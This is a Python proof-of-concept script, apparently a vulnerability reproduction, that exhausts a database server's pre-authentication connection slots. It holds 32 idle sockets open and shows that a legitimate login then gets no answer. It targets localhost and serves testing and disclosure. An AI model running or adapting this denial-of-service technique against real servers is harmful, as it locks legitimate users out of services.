#!/usr/bin/env python3
"""Pre-auth slot exhaustion: N idle TCP connections (no bytes sent) lock every new client out.

Usage: SRV-preauth-lockout.py <port> [holders=32] [rounds=3]
Expects a rizzdb-server on 127.0.0.1:<port> with default --max-pre-auth-connections (32).
Each round opens `holders` sockets that never send a startup packet, then times a legitimate
login attempt; holders are re-opened as the server's 10 s auth deadline reaps them.
"""
import socket, struct, sys, time

def startup(user):
    body = struct.pack("!i", 196608) + b"user\0" + user.encode() + b"\0\0"
    return struct.pack("!i", len(body) + 4) + body

def try_login(port):
    s = socket.create_connection(("127.0.0.1", port), timeout=5)
    s.sendall(startup("legit"))
    s.settimeout(5)
    data = b""
    try:
        while b"Z\0\0\0\5" not in data:
            d = s.recv(4096)
            if not d: break
            data += d
            if data[:1] == b"E": break
    except socket.timeout:
        pass
    s.close()
    if data[:1] == b"R": return "LOGIN OK"
    if data[:1] == b"E":
        return "REJECTED: " + data[5:].replace(b"\0", b" ").decode("latin1").strip()
    return f"NO ANSWER ({len(data)} bytes)"

port = int(sys.argv[1]); holders = int(sys.argv[2]) if len(sys.argv) > 2 else 32
rounds = int(sys.argv[3]) if len(sys.argv) > 3 else 3
print("baseline:", try_login(port))
t0 = time.time()
for r in range(rounds):
    held = [socket.create_connection(("127.0.0.1", port)) for _ in range(holders)]
    time.sleep(0.3)
    for probe in range(4):
        print(f"t={time.time()-t0:5.1f}s round {r} probe {probe} with {holders} silent sockets held:", try_login(port))
        time.sleep(2.2)
    for h in held: h.close()
time.sleep(0.5)
print("after release:", try_login(port))
